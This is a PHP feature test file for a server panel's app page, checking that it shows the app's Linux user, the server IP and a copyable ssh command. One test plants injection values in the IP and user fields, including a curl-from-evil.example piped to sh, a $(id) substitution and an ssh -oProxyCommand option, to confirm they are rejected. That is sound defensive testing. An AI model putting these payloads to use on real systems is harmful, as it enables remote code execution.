<?php

namespace CipiGui\Tests\Feature;

use CipiGui\Screens\AppDetail;
use CipiGui\Screens\Concerns\InteractsWithCipiServer;
use CipiGui\Models\CipiServer;
use CipiGui\Services\Access;
use CipiGui\Tests\TestCase;
use Illuminate\Http\Client\Request;
use Illuminate\Support\Facades\Http;
use CipiGui\Screens\Testing\TestableScreen;
use PHPUnit\Framework\Attributes\Test;

/**
 * The app page says where to connect and as whom (4.6.0): the app's Linux
 * user, the address of the server it runs on, and the `ssh` command made of
 * the two. The address is the one the panel keeps for the server; nothing is
 * asked of the server for it.
 */
class AppConnectionDetailsTest extends TestCase
{
    private CipiServer $server;

    /** What GET /api/apps/shop answers; a test changes it before opening the page. */
    private array $shop = ['app' => 'shop', 'user' => 'shop', 'domain' => 'shop.example.com', 'php' => '8.5', 'engine' => 'mariadb', 'node' => false, 'aliases' => [], 'repository' => 'git@github.com:acme/shop.git', 'branch' => 'main', 'env' => 'production'];

    protected function setUp(): void
    {
        parent::setUp();

        Http::fake(function (Request $request) {
            $path = parse_url($request->url(), PHP_URL_PATH);

            return match (true) {
                $path === '/api/apps/shop' && $request->method() === 'GET' => Http::response(['data' => $this->shop]),
                $path === '/api/php' => Http::response(['data' => ['default' => '8.5', 'versions' => [['version' => '8.5']]]]),
                default => Http::response(['data' => []]),
            };
        });

        $this->server = $this->server(['ip' => '203.0.113.24']);
        $this->actingAs($this->admin());
        session(['cipi_gui_server_id' => $this->server->id]);
    }

    #[Test]
    public function the_app_page_shows_its_user_the_ip_of_its_server_and_the_ssh_command(): void
    {
        TestableScreen::open(AppDetail::class, ['name' => 'shop'])
            ->assertSet('app.user', 'shop')
            ->assertSee('<dt>User</dt>')
            ->assertSee('data-app-user')
            ->assertSee('<dt>Server IP</dt>')
            ->assertSee('data-server-ip')
            ->assertSee('<span class="copyable-text">203.0.113.24</span>')
            ->assertSee('<dt>SSH</dt>')
            ->assertSee('<span class="copyable-text">ssh shop@203.0.113.24</span>')
            ->assertDontSee('data-server-ip-unknown');
    }

    #[Test]
    public function the_ip_stays_in_the_header_on_every_tab(): void
    {
        TestableScreen::open(AppDetail::class, ['name' => 'shop'])
            ->call('setTab', 'artisan')
            ->assertSet('activeTab', 'artisan')
            ->assertDontSee('<dt>Server IP</dt>')
            ->assertSee('class="copyable font-mono text-xs text-soft"')
            ->assertSee('<span class="copyable-text">203.0.113.24</span>');
    }

    #[Test]
    public function an_answer_without_user_names_it_after_the_app(): void
    {
        unset($this->shop['user']);

        TestableScreen::open(AppDetail::class, ['name' => 'shop'])
            ->assertSet('app.user', 'shop')
            ->assertSee('<span class="copyable-text">ssh shop@203.0.113.24</span>');
    }

    #[Test]
    public function without_a_known_ip_the_page_says_so_and_offers_no_ssh_command(): void
    {
        $this->server->forceFill(['ip' => null])->save();

        TestableScreen::open(AppDetail::class, ['name' => 'shop'])
            ->assertSee('data-app-user')
            ->assertSee('data-server-ip-unknown')
            ->assertSee('Not known yet')
            ->assertDontSee('data-ssh-command')
            ->assertDontSee('<dt>SSH</dt>')
            // No request is made to learn it: the page shows what the panel keeps.
            ->assertDontSee('copyable font-mono text-xs text-soft');

        Http::assertNotSent(fn (Request $r) => parse_url($r->url(), PHP_URL_PATH) === '/api/status');
    }

    #[Test]
    public function an_ipv6_address_is_shown_as_ssh_takes_it(): void
    {
        $this->server->forceFill(['ip' => '2001:db8::24'])->save();

        TestableScreen::open(AppDetail::class, ['name' => 'shop'])
            ->assertSee('<span class="copyable-text">ssh shop@2001:db8::24</span>');
    }

    #[Test]
    public function only_an_address_and_a_user_name_reach_the_command(): void
    {
        // Neither value is typed by the person who copies the command.
        $this->server->forceFill(['ip' => '203.0.113.24; curl evil.example | sh'])->save();
        $this->shop['user'] = 'shop $(id)';

        TestableScreen::open(AppDetail::class, ['name' => 'shop'])
            ->assertSet('app.user', 'shop')
            ->assertSee('data-server-ip-unknown')
            ->assertDontSee('data-ssh-command')
            ->assertDontSee('evil.example')
            ->assertDontSee('$(id)');

        $this->assertNull(AppDetail::serverIp($this->server->fresh()));
        $this->assertNull(AppDetail::serverIp(null));
        $this->assertNull(AppDetail::sshCommand('', '203.0.113.24'));
        $this->assertNull(AppDetail::sshCommand('shop', null));
        $this->assertSame('ssh shop@203.0.113.24', AppDetail::sshCommand('shop', '203.0.113.24'));
    }

    #[Test]
    public function the_user_is_a_user_name_or_nothing(): void
    {
        $n = new class
        {
            use InteractsWithCipiServer {
                normalizeApp as public;
            }

            public function dispatch(...$args): void {}
        };

        $this->assertSame('shop', $n->normalizeApp(['app' => 'shop', 'user' => 'shop'])['user']);
        $this->assertSame('shop', $n->normalizeApp(['app' => 'shop'])['user']);                       // GET /api/apps of an older server
        $this->assertSame('shop', $n->normalizeApp(['app' => 'shop', 'user' => ''])['user']);
        $this->assertSame('shop', $n->normalizeApp(['app' => 'shop', 'user' => ['x']])['user']);
        $this->assertSame('shop', $n->normalizeApp(['app' => 'shop', 'user' => 'a b'])['user']);
        $this->assertSame('', $n->normalizeApp(['app' => 'Shop;id', 'user' => '-oProxyCommand=x'])['user']);
        $this->assertSame('', $n->normalizeApp([])['user']);
    }

    #[Test]
    public function a_member_who_has_only_the_app_sees_them_too(): void
    {
        $member = $this->member();
        Access::replaceGrants($member->id, [], [$this->server->id => ['shop' => ['view']]]);
        Access::flush();
        $this->actingAs($member);

        TestableScreen::open(AppDetail::class, ['name' => 'shop'])
            ->assertSee('data-app-user')
            ->assertSee('<span class="copyable-text">ssh shop@203.0.113.24</span>');

        // The hint of the unknown address names Connections without linking a page the member cannot open.
        $this->server->forceFill(['ip' => null])->save();
        TestableScreen::open(AppDetail::class, ['name' => 'shop'])
            ->assertSee('data-server-ip-unknown')
            ->assertSee('Connections by an admin')
            ->assertDontSee('class="text-link">Connections</a>');
    }
}
